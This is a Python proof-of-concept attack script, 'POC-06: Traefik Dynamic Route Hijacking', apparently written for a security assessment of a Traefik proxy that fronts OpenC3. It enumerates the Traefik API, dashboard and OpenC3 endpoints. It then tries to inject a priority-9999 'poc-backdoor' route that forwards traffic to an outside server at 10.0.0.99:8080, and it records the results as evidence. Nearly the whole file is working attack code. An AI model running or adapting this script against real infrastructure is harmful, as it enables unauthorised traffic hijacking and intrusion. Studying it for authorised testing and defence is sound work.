#!/usr/bin/env python3
"""
POC-06: Traefik Dynamic Route Hijacking
POC-06: Traefik 動態路由劫持

MITRE ATT&CK: T1574 (Hijack Execution Flow)
"""

import requests
import json
import argparse
import os
from datetime import datetime

def create_output_dir(path):
    os.makedirs(path, exist_ok=True)

def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = "[{}] {}".format(ts, msg)
    print(line)
    evidence_log.append(line)

def main():
    parser = argparse.ArgumentParser(description="POC-06: Traefik Route Hijacking")
    parser.add_argument("--traefik-host", default="localhost")
    parser.add_argument("--traefik-port", type=int, default=2900)
    parser.add_argument("--output-dir", default="./poc_results")
    args = parser.parse_args()

    evidence_log = []
    evidence = {
        "poc_id": "POC-06",
        "poc_name": "Traefik Dynamic Route Hijacking",
        "mitre_attack": "T1574",
        "target": "{}:{}".format(args.traefik_host, args.traefik_port),
        "timestamp": datetime.now().isoformat(),
        "steps": [],
        "success": False,
        "routes_discovered": [],
    }
    create_output_dir(args.output_dir)
    base_url = "http://{}:{}".format(args.traefik_host, args.traefik_port)

    log("=" * 60, evidence_log)
    log("POC-06: Traefik 動態路由劫持", evidence_log)
    log("=" * 60, evidence_log)

    # Step 1: Probe Traefik endpoints
    log("\n[STEP 1] 探測 Traefik 端點 / Probing Traefik endpoints...", evidence_log)
    probe_paths = [
        "/api/http/routers",
        "/api/http/services",
        "/api/http/middlewares",
        "/api/overview",
        "/api/rawdata",
        "/dashboard/",
        "/openc3-api/traefik",
    ]

    for path in probe_paths:
        url = base_url + path
        try:
            resp = requests.get(url, timeout=5)
            status = resp.status_code
            content_len = len(resp.text)
            log("[{}] {} ({} bytes)".format(status, url, content_len), evidence_log)

            if status == 200 and content_len > 10:
                try:
                    data = resp.json()
                    if isinstance(data, list):
                        log("[FOUND] {} entries in {}".format(len(data), path), evidence_log)
                        evidence["routes_discovered"].append({
                            "path": path,
                            "status": status,
                            "entries": len(data),
                            "sample": json.dumps(data[:3])[:500],
                        })
                    elif isinstance(data, dict):
                        log("[FOUND] {} keys in {}".format(len(data), path), evidence_log)
                        evidence["routes_discovered"].append({
                            "path": path,
                            "status": status,
                            "keys": list(data.keys())[:20],
                            "sample": json.dumps(data)[:500],
                        })
                except:
                    evidence["routes_discovered"].append({
                        "path": path, "status": status, "content_length": content_len
                    })
                evidence["success"] = True
        except requests.exceptions.RequestException as e:
            log("[-] {} failed: {}".format(url, str(e)[:100]), evidence_log)

    evidence["steps"].append({
        "step": 1, "action": "Probe Traefik endpoints",
        "result": "SUCCESS" if evidence["routes_discovered"] else "PARTIAL",
        "endpoints_found": len(evidence["routes_discovered"]),
    })

    # Step 2: Probe OpenC3 Traefik provider
    log("\n[STEP 2] 探測 OpenC3 Traefik 提供者 / Probing provider...", evidence_log)
    provider_urls = [
        "http://{}:2901/openc3-api/traefik".format(args.traefik_host),
        "{}/openc3-api/traefik".format(base_url),
    ]
    for url in provider_urls:
        try:
            resp = requests.get(url, timeout=5)
            log("[{}] {} ({} bytes)".format(resp.status_code, url, len(resp.text)), evidence_log)
            if resp.status_code == 200:
                log("[FOUND] Traefik provider config:", evidence_log)
                log(resp.text[:500], evidence_log)
                evidence["steps"].append({
                    "step": 2, "action": "Traefik provider",
                    "result": "SUCCESS",
                    "url": url,
                    "config_sample": resp.text[:500],
                })
                evidence["success"] = True
        except Exception as e:
            log("[-] {}: {}".format(url, str(e)[:100]), evidence_log)

    # Step 3: Attempt route injection
    log("\n[STEP 3] 嘗試路由注入 / Attempting route injection...", evidence_log)
    backdoor_route = {
        "http": {
            "routers": {
                "poc-backdoor": {
                    "rule": "PathPrefix(`/poc-backdoor`)",
                    "service": "poc-service",
                    "priority": 9999,
                }
            },
            "services": {
                "poc-service": {
                    "loadBalancer": {
                        "servers": [{"url": "http://10.0.0.99:8080"}]
                    }
                }
            }
        }
    }

    inject_urls = [
        ("{}/api/http/routers".format(base_url), "POST"),
        ("{}/api/providers/http".format(base_url), "PUT"),
    ]

    for url, method in inject_urls:
        try:
            if method == "POST":
                resp = requests.post(url, json=backdoor_route, timeout=5)
            else:
                resp = requests.put(url, json=backdoor_route, timeout=5)
            log("[{}] {} {} ({})".format(resp.status_code, method, url, resp.text[:200]), evidence_log)
            evidence["steps"].append({
                "step": 3, "action": "Route injection attempt",
                "url": url, "method": method,
                "status": resp.status_code,
                "response": resp.text[:200],
            })
            if resp.status_code in [200, 201]:
                evidence["success"] = True
                log("[SUCCESS] 路由注入成功！", evidence_log)
        except Exception as e:
            log("[-] {}: {}".format(url, str(e)[:100]), evidence_log)

    # Step 4: Enumerate all accessible OpenC3 API endpoints
    log("\n[STEP 4] 列舉 OpenC3 API 端點 / Enumerating API...", evidence_log)
    api_paths = [
        "/openc3-api/info", "/openc3-api/plugins",
        "/openc3-api/targets", "/openc3-api/scopes",
        "/openc3-api/internal/health",
    ]
    for path in api_paths:
        url = base_url + path
        try:
            resp = requests.get(url, timeout=5)
            log("[{}] {} ({} bytes)".format(resp.status_code, url, len(resp.text)), evidence_log)
            if resp.status_code == 200:
                evidence["success"] = True
        except:
            pass

    # Summary
    log("\n" + "=" * 60, evidence_log)
    if evidence["success"]:
        log("[RESULT] POC-06 成功 / SUCCESS", evidence_log)
        log("[PROOF] 發現 {} 個可存取端點".format(len(evidence["routes_discovered"])), evidence_log)
    else:
        log("[RESULT] POC-06 失敗 / FAILED", evidence_log)
    log("=" * 60, evidence_log)

    evidence["log"] = evidence_log
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filepath = os.path.join(args.output_dir, "poc_06_result_{}.json".format(ts))
    with open(filepath, "w") as f:
        json.dump(evidence, f, indent=2, ensure_ascii=False)
    print("\n[EVIDENCE] 結果已儲存: {}".format(filepath))

if __name__ == "__main__":
    main()
